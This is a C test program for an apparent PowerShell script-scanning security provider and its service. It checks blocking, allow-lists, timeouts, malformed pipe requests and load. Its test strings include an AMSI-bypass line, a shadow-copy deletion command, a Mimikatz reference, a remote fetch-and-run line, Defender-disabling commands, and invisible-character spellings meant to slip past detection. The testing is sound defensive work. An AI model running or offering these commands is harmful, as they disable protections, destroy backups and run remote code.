/* The part that sits in PowerShell (src/gate.c) and the service's side of it (src/gatekeep.c), both in
 * this one program, with a pipe and a registry key of their own: nothing is put into any other program.
 * What is asked and answered, what happens when nobody answers, late, or somebody else does, questions
 * that are not as they should be, many at once, the numbers, and what Windows is told.
 * Usage: gate_test <scratch folder> <rules file> [<folder>]. Run it in the test VM, elevated. With a
 * folder, every .ps1 and .psm1 under it is asked about (read, not run): how long it takes, and which
 * of them would be stopped. With GATE_BUSY set: how long an answer takes while every processor is busy. */
#include <windows.h>
static int g_wait = 5000;       /* the PC may be busy with other tests: only what is about the time has the real one */
static HKEY g_hive;
#define SD_GATE_PIPE L"\\\\.\\pipe\\sheepdog-gate-test"
#define SD_GATE_WAIT_MS g_wait
#define GA_ANY_SESSION
#define GK_TELL t_tell
#define GK_HIVE g_hive
#include "../../src/gate.c"
#include "../../src/sheepdog.h"
static void t_tell(const SdRule* r, SdEvent* e, int act);      /* what would be written down and sent */
#include "../../src/gatekeep.c"
#include "t.h"

static struct { SdRule r; SdEvent e; int act; } g_said[64];
static volatile LONG g_said_n;
static void t_tell(const SdRule* r, SdEvent* e, int act) { int i = g_said_n; if (i < 64) { g_said[i].r = *r; g_said[i].e = *e; g_said[i].act = act; } InterlockedIncrement(&g_said_n); }
static const char* said(int i, const char* f) { int k; for (k = 0; k < g_said[i].e.field_count; k++) if (!strcmp(g_said[i].e.fields[k].name, f)) return g_said[i].e.fields[k].value; return ""; }
static int heard(int n) { int i; for (i = 0; i < 1000 && g_said_n < n; i++) Sleep(10); return g_said_n == n; }

/* --- a script as Windows hands it over --- */
typedef struct { IAmsiStream s; const wchar_t* app; const wchar_t* name; const void* text; ULONGLONG size; int bad; } Fake;
static HRESULT STDMETHODCALLTYPE fk_query(IAmsiStream* s, REFIID id, void** out) { (void)s; (void)id; *out = NULL; return E_NOINTERFACE; }
static ULONG STDMETHODCALLTYPE fk_ref(IAmsiStream* s) { (void)s; return 1; }
static HRESULT STDMETHODCALLTYPE fk_attr(IAmsiStream* s, AMSI_ATTRIBUTE a, ULONG cap, unsigned char* to, ULONG* got) {
    Fake* f = (Fake*)s;
    const void* from; ULONG n;
    if (f->bad) RaiseException(0xC0000005, 0, 0, NULL);
    if (a == AMSI_ATTRIBUTE_APP_NAME) { from = f->app; n = (ULONG)(wcslen(f->app) + 1) * 2; }
    else if (a == AMSI_ATTRIBUTE_CONTENT_NAME) { from = f->name; n = (ULONG)(wcslen(f->name) + 1) * 2; }
    else if (a == AMSI_ATTRIBUTE_CONTENT_SIZE) { from = &f->size; n = sizeof f->size; }
    else if (a == AMSI_ATTRIBUTE_CONTENT_ADDRESS) { from = &f->text; n = sizeof f->text; }
    else return E_NOTIMPL;
    *got = n;
    if (n > cap) return HRESULT_FROM_WIN32(ERROR_INSUFFICIENT_BUFFER);
    memcpy(to, from, n);
    return S_OK;
}
static HRESULT STDMETHODCALLTYPE fk_read(IAmsiStream* s, ULONGLONG at, ULONG n, unsigned char* to, ULONG* got) { (void)s; (void)at; (void)n; (void)to; *got = 0; return E_NOTIMPL; }
static IAmsiStreamVtbl FK = { fk_query, fk_ref, fk_ref, fk_attr, fk_read };
#define PSH L"PowerShell_C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe_10.0.26100.1"

static long long g_us;
static AMSI_RESULT ask_as(const wchar_t* app, const wchar_t* name, const wchar_t* text, size_t letters) {
    Fake f = { { &FK }, app, name, text, letters * 2, 0 };
    AMSI_RESULT r = (AMSI_RESULT)77;
    long long from = gk_now();
    IAntimalwareProvider_Scan(&g_ga_provider, &f.s, &r);
    g_us = gk_now() - from;
    return r;
}
static AMSI_RESULT ask(const wchar_t* text) { return ask_as(PSH, L"", text, wcslen(text)); }
static long long num(int what) { long long v; Sleep(5); AcquireSRWLockExclusive(&g_gk_lock); v = gk_day()->n[what]; ReleaseSRWLockExclusive(&g_gk_lock); return v; }

/* --- the service of this moment --- */
static int g_first = THREAD_PRIORITY_ABOVE_NORMAL;
static int begin(void) {
    int i;
    ResetEvent(g_gk_end);
    if (!g_gk_more) g_gk_more = CreateEventW(NULL, FALSE, FALSE, NULL);
    if (!gk_pipes()) return 0;
    for (i = 0; i < GK_THREADS; i++) { g_gk_ears[i] = CreateThread(NULL, 0, gk_ear, (LPVOID)(size_t)i, 0, NULL); SetThreadPriority(g_gk_ears[i], g_first); }
    g_gk_tell_thread = CreateThread(NULL, 0, gk_teller, NULL, 0, NULL);
    return 1;
}
static void leave(void) { int i; SetEvent(g_gk_end); WaitForMultipleObjects(GK_THREADS, g_gk_ears, TRUE, 5000); for (i = 0; i < GK_THREADS; i++) CloseHandle(g_gk_ears[i]); WaitForSingleObject(g_gk_tell_thread, 10000); CloseHandle(g_gk_tell_thread); }
static void fresh(void) { g_ga_missed = g_ga_fell = g_ga_row = 0; g_ga_rest = 0; }

/* somebody else's pipe of that name: takes whoever comes and says nothing. Its owner is `owner` (SDDL) */
static HANDLE other(const char* owner) {
    SECURITY_ATTRIBUTES sa = { sizeof sa, NULL, FALSE };
    char s[300];
    HANDLE h;
    snprintf(s, sizeof s, "O:%sD:(A;;GA;;;WD)", owner);
    if (!ConvertStringSecurityDescriptorToSecurityDescriptorA(s, SDDL_REVISION_1, &sa.lpSecurityDescriptor, NULL)) return INVALID_HANDLE_VALUE;
    h = CreateNamedPipeW(SD_GATE_PIPE, PIPE_ACCESS_DUPLEX | FILE_FLAG_OVERLAPPED, PIPE_TYPE_BYTE, 8, 65536, 65536, 0, &sa);
    LocalFree(sa.lpSecurityDescriptor);
    return h;
}
static void my_sid(char* out, int cap) {
    union { TOKEN_USER u; char b[200]; } u; HANDLE t; DWORD n; char* s = NULL;
    out[0] = 0;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &t)) { if (GetTokenInformation(t, TokenUser, &u, sizeof u, &n) && ConvertSidToStringSidA(u.u.User.Sid, &s)) { sd_copy(out, cap, s); LocalFree(s); } CloseHandle(t); }
}

/* a question by hand */
static HANDLE knock(void) { int i; HANDLE h; for (i = 0; i < 100; i++) { h = CreateFileW(SD_GATE_PIPE, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL); if (h != INVALID_HANDLE_VALUE) return h; WaitNamedPipeW(SD_GATE_PIPE, 200); } return INVALID_HANDLE_VALUE; }
static int refused(SdGateAsk q, DWORD send) { HANDLE h = knock(); DWORD n = 0; SdGateSay s; int r; WriteFile(h, &q, send, &n, NULL); r = !ReadFile(h, &s, sizeof s, &n, NULL) || !n; CloseHandle(h); return r; }

/* --- another program that asks: a copy of this one. It writes down that it went on --- */
#define BAD_ONE L"amsiutils"
static int child(const char* mark, int low) {
    AMSI_RESULT r;
    FILE* f;
    if (low) {                                      /* it asks as one with fewer rights than it has */
        HANDLE t, d; SID_IDENTIFIER_AUTHORITY a = SECURITY_MANDATORY_LABEL_AUTHORITY; TOKEN_MANDATORY_LABEL l; PSID sid;
        if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ALL_ACCESS, &t) || !DuplicateTokenEx(t, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenImpersonation, &d)) return 9;
        AllocateAndInitializeSid(&a, 1, SECURITY_MANDATORY_MEDIUM_RID, 0, 0, 0, 0, 0, 0, 0, &sid);
        l.Label.Sid = sid; l.Label.Attributes = SE_GROUP_INTEGRITY;
        if (!SetTokenInformation(d, TokenIntegrityLevel, &l, sizeof l + GetLengthSid(sid)) || !SetThreadToken(NULL, d)) return 9;
    }
    r = ask(BAD_ONE);
    if (low) SetThreadToken(NULL, NULL);
    f = fopen(mark, "wb");
    if (f) { fputs(r == AMSI_RESULT_DETECTED ? "stopped" : "ran", f); fclose(f); }
    return 7;
}
/* `exe` asks: its exit code, and what it wrote ("" = it did not get that far) */
static int send(const char* exe, const char* how, const char* mark, char* wrote) {
    STARTUPINFOA si = { sizeof si }; PROCESS_INFORMATION pi; char cmd[1500]; DWORD code = 99; FILE* f; size_t n = 0;
    DeleteFileA(mark);
    snprintf(cmd, sizeof cmd, "\"%s\" %s \"%s\"", exe, how, mark);
    if (!CreateProcessA(exe, cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) return -1;
    WaitForSingleObject(pi.hProcess, 20000); GetExitCodeProcess(pi.hProcess, &code);
    CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    f = fopen(mark, "rb"); if (f) { n = fread(wrote, 1, 20, f); fclose(f); } wrote[n] = 0;
    return (int)code;
}

/* --- many at once --- */
static volatile LONG g_wrong;
static long long g_all_us[64 * 100];
static volatile LONG g_all_n;
static DWORD WINAPI crowd(LPVOID arg) {
    int i;
    for (i = 0; i < 40; i++) {
        int bad = (i + (int)(size_t)arg) % 7 == 0;
        Fake f = { { &FK }, PSH, L"", bad ? L"$t = [Ref].Assembly.GetType('System.Management.Automation.Am'+'siUtils')" : L"Get-ChildItem | Sort-Object Length", 0, 0 };
        AMSI_RESULT r; long long from = gk_now();
        f.size = wcslen((const wchar_t*)f.text) * 2;
        IAntimalwareProvider_Scan(&g_ga_provider, &f.s, &r);
        g_all_us[InterlockedIncrement(&g_all_n) - 1] = gk_now() - from;
        if ((r == AMSI_RESULT_DETECTED) != bad) InterlockedIncrement(&g_wrong);
    }
    return 0;
}
static int by_size(const void* a, const void* b) { long long x = *(const long long*)a, y = *(const long long*)b; return x < y ? -1 : x > y; }

/* --- a busy PC: every processor has two programs that never rest --- */
static volatile LONG g_burn;
static DWORD WINAPI burn(LPVOID arg) { volatile double x = 1; (void)arg; while (g_burn) x = x * 1.0000001 + 1; return 0; }
static void busy(int first) {
    SYSTEM_INFO si; HANDLE b[64]; long long us[300]; int i, n, late = 0;
    static const wchar_t T[] = L"Get-ChildItem | Sort-Object Length";
    GetSystemInfo(&si); n = (int)si.dwNumberOfProcessors * 2; if (n > 64) n = 64;
    g_first = first; if (!begin()) return;
    g_burn = 1; g_wait = 50; fresh();
    for (i = 0; i < n; i++) b[i] = CreateThread(NULL, 0, burn, NULL, 0, NULL);
    for (i = 0; i < 300; i++) { ask_as(PSH, L"", T, wcslen(T)); us[i] = g_us; if (g_ga_missed) { late++; fresh(); } Sleep(1); }
    g_burn = 0; WaitForMultipleObjects((DWORD)n, b, TRUE, 10000);
    leave(); g_wait = 5000; fresh();
    qsort(us, 300, sizeof us[0], by_size);
    printf("  busy (%d on %lu processors), the answering %s: %d of 300 too late; %.2f ms (half), %.2f (99%%), %.2f (the longest)\n", n, si.dwNumberOfProcessors, first ? "a little before the others" : "like any other", late, us[150] / 1000.0, us[297] / 1000.0, us[299] / 1000.0);
}

/* --- the scripts of this PC --- */
static long long g_look[40000];
static int g_look_n, g_look_hits;
static void folder(const wchar_t* dir) {
    wchar_t p[1024]; WIN32_FIND_DATAW fd; HANDLE f;
    swprintf(p, 1024, L"%ls\\*", dir);
    f = FindFirstFileW(p, &fd);
    if (f == INVALID_HANDLE_VALUE) return;
    do {
        size_t n = wcslen(fd.cFileName);
        if (fd.cFileName[0] == '.' || (fd.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT)) continue;
        swprintf(p, 1024, L"%ls\\%ls", dir, fd.cFileName);
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) { folder(p); continue; }
        if (n > 4 && (_wcsicmp(fd.cFileName + n - 4, L".ps1") == 0 || _wcsicmp(fd.cFileName + n - 5, L".psm1") == 0) && g_look_n < 40000 && fd.nFileSizeLow < 4000000) {
            FILE* h = _wfopen(p, L"rb");
            char* b = (char*)malloc(fd.nFileSizeLow + 1);
            wchar_t* w = (wchar_t*)malloc((fd.nFileSizeLow + 1) * sizeof *w);
            size_t got = h ? fread(b, 1, fd.nFileSizeLow, h) : 0;
            int m; char id[64]; long long from;
            if (h) fclose(h);
            if (got > 1 && (unsigned char)b[0] == 0xff && (unsigned char)b[1] == 0xfe) { m = (int)(got / 2 - 1); memcpy(w, b + 2, (size_t)m * 2); }
            else m = MultiByteToWideChar(CP_UTF8, 0, b, (int)got, w, (int)got);
            if (m > SD_GATE_LETTERS) m = SD_GATE_LETTERS;
            from = gk_now();
            if (sd_script_stops(w, (size_t)m, 0, id)) { g_look_hits++; printf("  would be stopped: %ls (%s)\n", p, id); }
            g_look[g_look_n++] = gk_now() - from;
            free(b); free(w);
        }
    } while (FindNextFileW(f, &fd));
    FindClose(f);
}

int main(int argc, char** argv) {
    static SdRuleSet rs;
    static wchar_t big[SD_GATE_LETTERS + 5000];
    GkDay d[GK_DAYS];
    char path[600], sid[200], v[300];
    HANDLE h, t[50];
    IClassFactory* cf; IAntimalwareProvider* ap; LPWSTR nm = NULL;
    SdGateAsk q;
    long long was, slow;
    int i, n;
    if (argc == 3 && !strncmp(argv[1], "--child", 7)) return child(argv[2], argv[1][7] != 0);
    g_gk_end = CreateEventW(NULL, TRUE, FALSE, NULL);
    CHECK(argc > 2 && rules_load(argv[2], &rs) > 0, "the rules are read");
    sd_script_rules(&rs);
    if (argc > 3) {
        MultiByteToWideChar(CP_ACP, 0, argv[3], -1, big, 1024);
        folder(big);
        qsort(g_look, (size_t)g_look_n, sizeof g_look[0], by_size);
        if (g_look_n) printf("  %d scripts, %d would be stopped; a look takes %.2f ms (half of them), %.2f (99%%), %.2f (99.9%%), %.2f (the longest)\n", g_look_n, g_look_hits,
               g_look[g_look_n / 2] / 1000.0, g_look[g_look_n * 99 / 100] / 1000.0, g_look[g_look_n * 999LL / 1000] / 1000.0, g_look[g_look_n - 1] / 1000.0);
        return FINISH("gate_test");
    }
    if (argc == 3 && getenv("GATE_BUSY")) { busy(THREAD_PRIORITY_NORMAL); busy(THREAD_PRIORITY_ABOVE_NORMAL); busy(THREAD_PRIORITY_NORMAL); busy(THREAD_PRIORITY_ABOVE_NORMAL); return FINISH("gate_test"); }
    if (!test_is_elevated()) { SKIP("not elevated: the other end would not be taken for the service"); return FINISH("gate_test"); }
    snprintf(path, sizeof path, "%s\\gate.tsv", argv[1]);

    /* --- as Windows makes it --- */
    CHECK(DllGetClassObject(&GA_CLASS, &GA_FACTORY, (void**)&cf) == S_OK && cf->lpVtbl->CreateInstance(cf, NULL, &GA_PROVIDER, (void**)&ap) == S_OK
          && IAntimalwareProvider_DisplayName(ap, &nm) == S_OK && wcscmp(nm, L"sheepdog") == 0, "the class, an object of it, its name");
    CHECK(DllGetClassObject(&GA_PROVIDER, &GA_FACTORY, (void**)&cf) == CLASS_E_CLASSNOTAVAILABLE && !cf && DllCanUnloadNow() == S_FALSE, "...and no other class");
    CLSIDFromString(SD_GATE_ID, (CLSID*)&q);
    CHECK(memcmp(&q, &GA_CLASS, sizeof GA_CLASS) == 0, "the number of the class is the one that Windows is told");

    /* --- nobody there --- */
    CHECK(ask(L"Write-Output 1") == AMSI_RESULT_NOT_DETECTED && g_us < 20000, "no service: it runs at once (%lld us)", g_us);

    /* --- asked and answered --- */
    CHECK(begin(), "the pipe");
    CHECK(ask(L"Write-Output 1") == AMSI_RESULT_NOT_DETECTED && num(K_ALL) == 1 && num(K_NEW) == 1 && num(K_MISSED) == 1, "a question is counted, and the one that nobody heard");
    CHECK(ask(L"[Ref].Assembly.GetType('System.Management.Automation.Am'+'siUtils')") == AMSI_RESULT_NOT_DETECTED && num(K_STOP) == 1 && num(K_NEW) == 1, "one that would be stopped runs: it is only counted");
    CHECK(num(K_STOPPED) == 0 && g_said_n == 0, "...and nobody is told");
    g_gk_stops = 1;
    CHECK(ask(L"[Ref].Assembly.GetType('System.Management.Automation.Am'+'siUtils')") == AMSI_RESULT_DETECTED && num(K_STOPPED) == 1, "...and is stopped once more than counting is wanted");

    /* --- what is said of it. (It was asked by this program, which is never ended: the script alone was stopped) --- */
    CHECK(heard(1) && g_said[0].act == SD_ACT_SCRIPT_ONLY && !strcmp(g_said[0].r.id, "ps_script_amsi_off") && !strcmp(g_said[0].r.level, "high") && g_said[0].r.title[0] && g_said[0].r.ja[0] && num(K_LEFT) == 1, "one notice, an important one, in the words of the rule");
    CHECK(strstr(said(0, SD_SCRIPT_FIELD), "siUtils") && strlen(said(0, "ScriptHash")) == 64 && atoi(said(0, "ProcessId")) == (int)GetCurrentProcessId() && !said(0, "ScriptCut")[0] && !said(0, "ScriptPath")[0], "...with the place in it, its fingerprint, and who asked");
    { static const wchar_t T[] = L"[Ref].Assembly.GetType('System.Management.Automation.Am'+'siUtils')"; size_t k = wcslen(T);
      CHECK(sd_gate_stopped(GetCurrentProcessId(), (unsigned)k * 2, T, k) && !sd_gate_stopped(GetCurrentProcessId() + 4, (unsigned)k * 2, T, k) && !sd_gate_stopped(GetCurrentProcessId(), (unsigned)k * 2 - 2, T, k - 1), "what Windows writes down of the same one is known, another program's is not"); }
    { char exe[600], me[600], mark[600], w[30]; wchar_t wexe[600]; long long left, gone = num(K_GONE); int c;
      GetModuleFileNameA(NULL, me, sizeof me); snprintf(exe, sizeof exe, "%s\\powershell.exe", argv[1]); snprintf(mark, sizeof mark, "%s\\went-on.txt", argv[1]);
      MultiByteToWideChar(CP_ACP, 0, exe, -1, wexe, 600);
      CopyFileA(me, exe, FALSE);
      CHECK(gk_is_ps(L"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", 1) == 1 && gk_is_ps(L"C:\\Windows\\System32\\cmd.exe", 1) == 0, "the PowerShell of Windows is one, another program is not");
      left = num(K_LEFT);
      c = send(exe, "--child", mark, w);
      CHECK(c == 7 && !strcmp(w, "stopped") && heard(2) && g_said[1].act == SD_ACT_SCRIPT_ONLY && num(K_LEFT) == left + 1 && gk_is_ps(wexe, 0) == 0, "a program that only has its name is not ended (%d %s)", c, w);
      for (i = 0; i < 8; i++) if (_wcsicmp(g_gk_ps[i].path, wexe) == 0) g_gk_ps[i].is = 1;         /* (as if Microsoft had signed it) */
      c = send(exe, "--child", mark, w);
      CHECK(c == 1 && !w[0] && heard(3) && g_said[2].act == SD_ACT_SCRIPT && num(K_LEFT) == left + 1 && num(K_GONE) == gone && strstr(said(2, "Image"), "powershell.exe"), "PowerShell is ended, and nothing behind the script runs (%d %s)", c, w);
      c = send(exe, "--child-low", mark, w);
      CHECK(c == 7 && !strcmp(w, "stopped") && heard(4) && g_said[3].act == SD_ACT_SCRIPT_ONLY, "one that asks with other rights than it has is not ended (%d %s)", c, w);
      DeleteFileA(exe); DeleteFileA(mark); }

    /* --- the ones that are let run --- */
    snprintf(g_gk_list_path, sizeof g_gk_list_path, "%s\\gate-allow.txt", argv[1]); DeleteFileA(g_gk_list_path);
    was = num(K_STOPPED);
    gk_list_take("7925a6456524e69fb2923cbc1cabb3b0463de3e4e683d7386a3682c314f4677b");
    CHECK(ask(BAD_ONE) == AMSI_RESULT_NOT_DETECTED && num(K_ALLOWED) == 1 && num(K_STOPPED) == was, "a script on the list runs, and is counted");
    CHECK(ask(L"amsiutils ") == AMSI_RESULT_DETECTED, "...with one letter more it is stopped");
    g_gk_list_n = 0; gk_list_load();
    CHECK(g_gk_list_n == 1 && ask(BAD_ONE) == AMSI_RESULT_NOT_DETECTED, "...the list outlasts the service");
    gk_list_take("not one, 1234, 7925a6456524e69fb2923cbc1cabb3b0463de3e4e683d7386a3682c314f4677 7925a6456524e69fb2923cbc1cabb3b0463de3e4e683d7386a3682c314f4677b0 7925A6456524E69FB2923CBC1CABB3B0463DE3E4E683D7386A3682C314F4677B");
    CHECK(g_gk_list_n == 0 && GetFileAttributesA(g_gk_list_path) == INVALID_FILE_ATTRIBUTES && ask(BAD_ONE) == AMSI_RESULT_DETECTED, "what is no fingerprint lets nothing run, and an empty list is no file");
    { static char many[300 * 65 + 1]; for (i = 0; i < 300; i++) snprintf(many + 65 * i, 66, "%064x ", i); gk_list_take(many); CHECK(g_gk_list_n == GK_ALLOWED, "no more than there is room for"); gk_list_take(""); }
    CHECK(ask(L"gwmi Win32_ShadowCopy | % { $_.Delete() }") == AMSI_RESULT_DETECTED && ask(L"$x = 'sekurlsa::x'; & $y $x") == AMSI_RESULT_DETECTED, "the other two");
    CHECK(ask(L"# amsiutils, sekurlsa::\nWrite-Output 1") == AMSI_RESULT_NOT_DETECTED && ask(L"Write-Host 'Invoke-Mimikatz was found'") == AMSI_RESULT_NOT_DETECTED, "a comment, and words that are only shown, run");
    CHECK(ask(L"Set-MpPreference -DisableRealtimeMonitoring $true") == AMSI_RESULT_NOT_DETECTED && ask(L"Clear-EventLog -LogName x") == AMSI_RESULT_NOT_DETECTED
          && ask(L"iex (iwr https://x.example/a).Content") == AMSI_RESULT_NOT_DETECTED, "what the other rules are about runs");
    { static const wchar_t* const BY_LOOK[] = { L"& $x 'am\x200bsiUtils'", L"& $x 'a\x200cm\x200ds\x2060i\xfeffU\xad" L"tils'", L"& $x 'am\xdb40\xdc41siUtils'", L"& $x '\xe1ms\xeeUt\xecls'", L"& $x 'a\x0301msiUtils'",
          L"& $x '\xff41\xff4d\xff53\xff49\xff35\xff54\xff49\xff4c\xff53'", L"& $x '\xd835\xdc1a\xd835\xdc26siUtils'", L"& $x \x2018" L"amsiUtils\x2019", L"& $x (\x201c" L"am\x201d + \x201csiUtils\x201d)", L"& $x 'am\xd800\x200bsiUtils\xd800 amsi\x200bUtils'" };
      static const wchar_t* const FINE[] = { L"& $x 'caf\xe9 \xd83d\xdc68\x200d\xd83d\xdcbb \xff21\xff22\xff23 \x65e5\x672c\x8a9e'", L"Write-Host 'am\x200bsiUtils'", L"# am\x200bsiUtils\nGet-Date", L"& $x 'am\x3000siUtils'" };
      for (i = n = 0; i < 10; i++) if (ask(BY_LOOK[i]) != AMSI_RESULT_DETECTED) { printf("  not stopped: %d\n", i); n++; }
      CHECK(n == 0, "letters that cannot be seen between, marks on them, wide and styled ones, other quotes: by its look it is the same word");
      for (i = n = 0; i < 4; i++) if (ask(FINE[i]) != AMSI_RESULT_NOT_DETECTED) { printf("  stopped: %d\n", i); n++; }
      CHECK(n == 0, "...other texts with such letters run, and where it is only shown or noted"); }
    was = num(K_ALL);
    CHECK(ask_as(L"VBScript", L"", L"amsiutils", 9) == AMSI_RESULT_NOT_DETECTED && ask_as(L"OFFICE_VBA", L"", L"amsiutils", 9) == AMSI_RESULT_NOT_DETECTED
          && ask_as(L"", L"", L"amsiutils", 9) == AMSI_RESULT_NOT_DETECTED && num(K_ALL) == was, "other programs are not asked about");
    CHECK(ask_as(PSH, L"C:\\a\\B.PSD1", L"amsiutils", 9) == AMSI_RESULT_NOT_DETECTED && num(K_LIST) == 1 && ask_as(PSH, L"C:\\a\\b.ps1", L"amsiutils", 9) == AMSI_RESULT_DETECTED, "what a module holds is a list, a file of its own is not");
    CHECK(ask_as(PSH, L"", L"", 0) == AMSI_RESULT_NOT_DETECTED, "an empty one");
    for (i = 0; i < 5000; i++) big[i] = 'n';
    big[5000] = 0;
    CHECK(ask_as(PSH, big, L"amsiutils", 9) == AMSI_RESULT_DETECTED, "a name without an end is left out, the script is not");

    /* --- with the real 50 ms, on a PC that may be busy with the other tests: told, not judged --- */
    { int late = 0; long long most = 0; g_wait = 50;
      for (i = 0; i < 400; i++) { ask(L"[Ref].Assembly.GetType('System.Management.Automation.Am'+'siUtils')"); if (g_us > most) most = g_us; if (g_ga_missed) { late++; fresh(); } Sleep(10); }
      g_wait = 5000; printf("  400 questions in five seconds: %d too late, %.2f ms the longest\n", late, most / 1000.0); }

    /* --- a long one --- */
    for (i = 0; i < SD_GATE_LETTERS + 4000; i++) big[i] = i % 60 == 59 ? '\n' : i % 9 ? 'a' : ' ';
    was = num(K_CUT);
    i = (int)ask_as(PSH, L"", big, SD_GATE_LETTERS + 4000); slow = g_us;
    CHECK(i == AMSI_RESULT_NOT_DETECTED, "longer than what is handed over: %lld us in the program", slow);
    Sleep(300);
    CHECK(num(K_CUT) == was + 1, "...counted as cut");
    fresh();
    memcpy(big, L"amsiutils\n", 20);
    { char hex[65]; gk_hash(big, SD_GATE_LETTERS * 2, hex); gk_list_take(hex); }
    CHECK(ask_as(PSH, L"", big, SD_GATE_LETTERS + 4000) == AMSI_RESULT_DETECTED && num(K_ALLOWED) == 2, "...and never let run by what came of it");
    gk_list_take("");
    fresh();

    /* --- the program itself falls over --- */
    {
        Fake f = { { &FK }, PSH, L"", L"x", 2, 1 };
        AMSI_RESULT r = (AMSI_RESULT)77;
        was = num(K_FELL);
        CHECK(IAntimalwareProvider_Scan(&g_ga_provider, &f.s, &r) == S_OK && r == AMSI_RESULT_NOT_DETECTED, "an exception in here: it runs");
        ask(L"1");
        CHECK(num(K_FELL) == was + 1 && g_ga_fell == 0, "...and is told with the next question, once");
    }
    {
        Fake f = { { &FK }, PSH, L"", (void*)0x10, 200, 0 };
        AMSI_RESULT r = (AMSI_RESULT)77;
        CHECK(IAntimalwareProvider_Scan(&g_ga_provider, &f.s, &r) == S_OK && r == AMSI_RESULT_NOT_DETECTED, "a text that is not there");
        fresh();
    }

    /* --- questions that are not as they should be --- */
    was = num(K_BROKEN);
    memset(&q, 0, sizeof q); q.magic = SD_GATE_MAGIC; q.text = q.whole = 20;
    { SdGateAsk x = q; x.magic++; n = refused(x, sizeof x); x = q; x.text = x.whole = 0xfffffffe; n += refused(x, sizeof x); x = q; x.name = 1u << 20; n += refused(x, sizeof x);
      x = q; x.text = 21; n += refused(x, sizeof x); x = q; x.whole = 2; n += refused(x, sizeof x); n += refused(q, sizeof q); n += refused(q, 7); }
    CHECK(n == 7 && num(K_BROKEN) >= was + 7, "a wrong mark, lengths that lie, half a question, a text that does not come: refused (%d)", n);
    { HANDLE k[GK_THREADS]; for (i = 0; i < GK_THREADS; i++) k[i] = knock(); g_wait = 50; i = ask(L"amsiutils") == AMSI_RESULT_NOT_DETECTED; slow = g_us; g_wait = 5000; Sleep(250); fresh();
      CHECK(i && slow < 300000, "somebody who says nothing does not hold the program up (%lld us)", slow);
      CHECK(ask(L"amsiutils") == AMSI_RESULT_DETECTED, "...and a moment later there is an answer again");
      for (i = 0; i < GK_THREADS; i++) CloseHandle(k[i]); }

    /* --- many at once --- */
    was = num(K_ALL);
    for (i = 0; i < 50; i++) t[i] = CreateThread(NULL, 0, crowd, (LPVOID)(size_t)i, 0, NULL);
    WaitForMultipleObjects(50, t, TRUE, 60000);
    qsort(g_all_us, (size_t)g_all_n, sizeof g_all_us[0], by_size);
    CHECK(g_all_n == 2000 && g_wrong == 0 && num(K_ALL) == was + 2000, "50 at once, 2000 questions: %ld wrong; %.2f ms (half), %.2f (99%%), %.2f (the longest)", g_wrong, g_all_us[1000] / 1000.0, g_all_us[1980] / 1000.0, g_all_us[1999] / 1000.0);

    /* --- the numbers --- */
    sd_copy(g_gk_path, sizeof g_gk_path, path);
    gk_save();
    n = gk_load(path, d);
    CHECK(n == 1 && d[0].day == gk_today() && memcmp(d[0].n, g_gk_days[g_gk_n - 1].n, sizeof d[0].n) == 0 && d[0].n[K_1] + d[0].n[K_10] + d[0].n[K_50] + d[0].n[K_MORE] == d[0].n[K_ALL], "the numbers are in the file, and every question has its time");
    { FILE* f = fopen(path, "ab"); fprintf(f, "20270101\t1\t2\nx\n-5\t1\n"); fclose(f); CHECK(gk_load(path, d) == 1, "lines that are not whole are left out"); }
    { FILE* f = fopen(path, "wb"); fprintf(f, "day\n20270101\t1\t2\t3\t4\t5\t6\t7\t8\t9\t10\t11\t12\t13\t14\n"); fclose(f); CHECK(gk_load(path, d) == 1 && d[0].n[K_MOST] == 14 && d[0].n[K_STOPPED] == 0 && d[0].n[K_ALLOWED] == 0, "a line of the version before is read"); }
    i = g_said_n;
    CHECK(i >= 5 && i <= 2 * GK_TOLD, "hundreds were stopped: no more than %d notices in a minute (%d)", GK_TOLD, i);
    leave();
    CHECK(ask(L"amsiutils") == AMSI_RESULT_NOT_DETECTED && g_us < 20000, "the service has gone: it runs at once (%lld us)", g_us);

    /* --- somebody else answers, or nobody does --- */
    my_sid(sid, sizeof sid);
    h = other(sid);
    CHECK(h != INVALID_HANDLE_VALUE && ask(L"a secret") == AMSI_RESULT_NOT_DETECTED && g_us < 20000, "a pipe that is not the service's (%lld us)", g_us);
    { DWORD there = 1; PeekNamedPipe(h, NULL, 0, NULL, &there, NULL); CHECK(there == 0 || GetLastError() == ERROR_BROKEN_PIPE, "...is told nothing"); }
    CHECK(!begin(), "...and the service does not join it");
    CloseHandle(h);
    { HANDLE k[4]; for (i = 0; i < 4; i++) k[i] = other("BA");
      fresh(); slow = 0; g_wait = 50;
      for (i = 0; i < 3; i++) { ask(L"1"); if (g_us > slow) slow = g_us; }
      CHECK(slow > 40000 && slow < 300000 && g_ga_rest != 0, "a service that does not answer: %lld us at most, three times", slow);
      ask(L"1");
      CHECK(g_us < 20000 && g_ga_missed == 4, "...then it is not asked for a while (%lld us)", g_us);
      for (i = 0; i < 4; i++) CloseHandle(k[i]); }

    /* --- what Windows is told --- */
    RegDeleteTreeA(HKEY_CURRENT_USER, "Software\\sheepdog-gate-test");
    RegCreateKeyExA(HKEY_CURRENT_USER, "Software\\sheepdog-gate-test", 0, NULL, 0, KEY_ALL_ACCESS, NULL, &g_hive, NULL);
    sd_copy(g_gk_dir, sizeof g_gk_dir, argv[1]);
    snprintf(path, sizeof path, "%s\\" SD_GATE_DLL, argv[1]); DeleteFileA(path);
    #define LIST "SOFTWARE\\Microsoft\\AMSI\\Providers\\{8F3C2A51-6B0D-4E7A-9C44-5D1E0A7B2F36}"
    #define CLASS "SOFTWARE\\Classes\\CLSID\\{8F3C2A51-6B0D-4E7A-9C44-5D1E0A7B2F36}"
    gk_settle(NULL); gk_read(LIST, KEY_WOW64_64KEY, NULL, v, sizeof v);
    CHECK(!v[0], "without its file nothing is told");
    fclose(fopen(path, "wb"));
